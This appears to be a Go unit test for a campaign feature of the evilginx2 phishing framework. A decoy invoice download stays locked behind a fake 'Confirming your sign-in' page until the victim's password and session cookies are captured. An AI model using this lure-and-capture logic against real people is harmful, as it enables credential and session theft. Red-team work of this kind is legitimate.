package core

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/kgretzky/evilginx2/database"
)

func TestCampaignDownloadGatedUntilCredentialsAndCookies(t *testing.T) {
	tmp := t.TempDir()
	cfg := testCampaignConfig()
	cfg.phishletsDir = filepath.Join(tmp, "phishlets")
	cp := cfg.GetCampaign("demo")
	cp.DownloadFile = "doc_test.pdf"
	cp.DownloadName = "Invoice.pdf"
	dir := campaignUploadsDir(cfg)
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, cp.DownloadFile), []byte("PDFDATA"), 0o600); err != nil {
		t.Fatal(err)
	}
	db, err := database.NewDatabase(filepath.Join(tmp, "dl.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = db.Close() })
	p := &HttpProxy{cfg: cfg, db: db, sessions: map[string]*Session{}, sids: map[string]int{}}

	tok, _, err := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "victim@example.com", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	get := func(path string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, "https://go.example.com"+path, nil)
		req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
		w := httptest.NewRecorder()
		p.serveCampaign(w, req)
		return w
	}

	// Before any session capture: waiting page with no download button/url.
	w := get("/c/demo/ready?t=" + url.QueryEscape(tok))
	if w.Code != http.StatusOK || !strings.Contains(w.Body.String(), "Confirming your sign-in") {
		t.Fatalf("waiting page status=%d body=%.300s", w.Code, w.Body.String())
	}
	if strings.Contains(w.Body.String(), "/c/demo/file?t=") || strings.Contains(w.Body.String(), "Download Invoice.pdf") {
		t.Error("download link exposed before capture")
	}
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok)); fw.Code != http.StatusForbidden {
		t.Errorf("file before capture status=%d, want 403", fw.Code)
	}

	// Seed an authenticated capture for the token email.
	if err := db.CreateSession("cap-1", "google", "https://accounts.example.com/lure", "ua", "198.51.100.1"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("cap-1", "victim@example.com")
	_ = db.SetSessionPassword("cap-1", "secret")
	_ = db.SetSessionCustom("cap-1", "campaign", "demo")
	_ = db.SetSessionCustom("cap-1", "lead_email", "victim@example.com")
	_ = db.SetSessionStage("cap-1", database.StageAuthenticated)
	if err := db.SetSessionCookieTokens("cap-1", map[string]map[string]*database.CookieToken{
		".google.com": {"SID": {Name: "SID", Value: "ok", Path: "/"}},
	}); err != nil {
		t.Fatal(err)
	}

	ready := get("/c/demo/ready?t=" + url.QueryEscape(tok))
	if ready.Code != http.StatusOK || !strings.Contains(ready.Body.String(), "Your document is ready") || !strings.Contains(ready.Body.String(), "/c/demo/file?t=") {
		t.Fatalf("ready page wrong: %d %.400s", ready.Code, ready.Body.String())
	}
	file := get("/c/demo/file?t=" + url.QueryEscape(tok))
	if file.Code != http.StatusOK || file.Body.String() != "PDFDATA" {
		t.Fatalf("file status=%d body=%q", file.Code, file.Body.String())
	}
	if cd := file.Header().Get("Content-Disposition"); !strings.Contains(cd, "Invoice.pdf") {
		t.Errorf("attachment disposition = %q", cd)
	}

	// Dynamic review sessions are not downloadable until verification passes.
	tok2, _, _ := EncodeCampaignToken(cfg.GetCampaignSecret(), cp, "review@example.com", time.Now())
	if err := db.CreateSession("cap-2", "dynamic", "https://go.example.com/c/demo/portal", "ua", "198.51.100.2"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("cap-2", "review@example.com")
	_ = db.SetSessionPassword("cap-2", "pw")
	_ = db.SetSessionCustom("cap-2", "campaign", "demo")
	_ = db.SetSessionCustom("cap-2", "lead_email", "review@example.com")
	_ = db.SetSessionCustom("cap-2", "verification_status", "needs_review")
	_ = db.SetSessionStage("cap-2", database.StageAuthenticated)
	_ = db.SetSessionCookieTokens("cap-2", map[string]map[string]*database.CookieToken{
		".yahoo.com": {"A1": {Name: "A1", Value: "ok", Path: "/"}},
	})
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok2)); fw.Code != http.StatusForbidden {
		t.Errorf("needs_review file status=%d, want 403", fw.Code)
	}
	_ = db.SetSessionCustom("cap-2", "verification_status", "verified")
	if fw := get("/c/demo/file?t=" + url.QueryEscape(tok2)); fw.Code != http.StatusOK {
		t.Errorf("verified dynamic file status=%d, want 200", fw.Code)
	}

	// Provider redirect carries the gated return/download params.
	req := httptest.NewRequest(http.MethodGet, "https://go.example.com/c/demo?login_hint=victim%40gmail.com", nil)
	req.Header.Set("User-Agent", "Mozilla/5.0 Chrome/131")
	rw := httptest.NewRecorder()
	p.serveCampaign(rw, req)
	if rw.Code != http.StatusFound {
		t.Fatalf("provider redirect status=%d", rw.Code)
	}
	loc, _ := url.Parse(rw.Header().Get("Location"))
	if loc == nil || loc.Query().Get("dl") == "" || loc.Query().Get("back") == "" {
		t.Errorf("provider redirect missing download handoff: %q", rw.Header().Get("Location"))
	}
	if !strings.Contains(loc.Query().Get("back"), "/c/demo/ready?t=") {
		t.Errorf("back url = %q", loc.Query().Get("back"))
	}

	// BitM sessions parse the same handoff from the virtual lure URL.
	bs := &Session{}
	campaignApplyDownloadHandoff(bs, url.Values{"dl": {"/c/demo/file?t=abc"}, "back": {"https://go.example.com/c/demo/ready?t=abc"}})
	if !strings.Contains(bs.RedirectURL, "ready=1") || !strings.Contains(bs.RedirectURL, "https://go.example.com/c/demo/ready?t=abc") {
		t.Errorf("bitm download handoff = %q", bs.RedirectURL)
	}
}
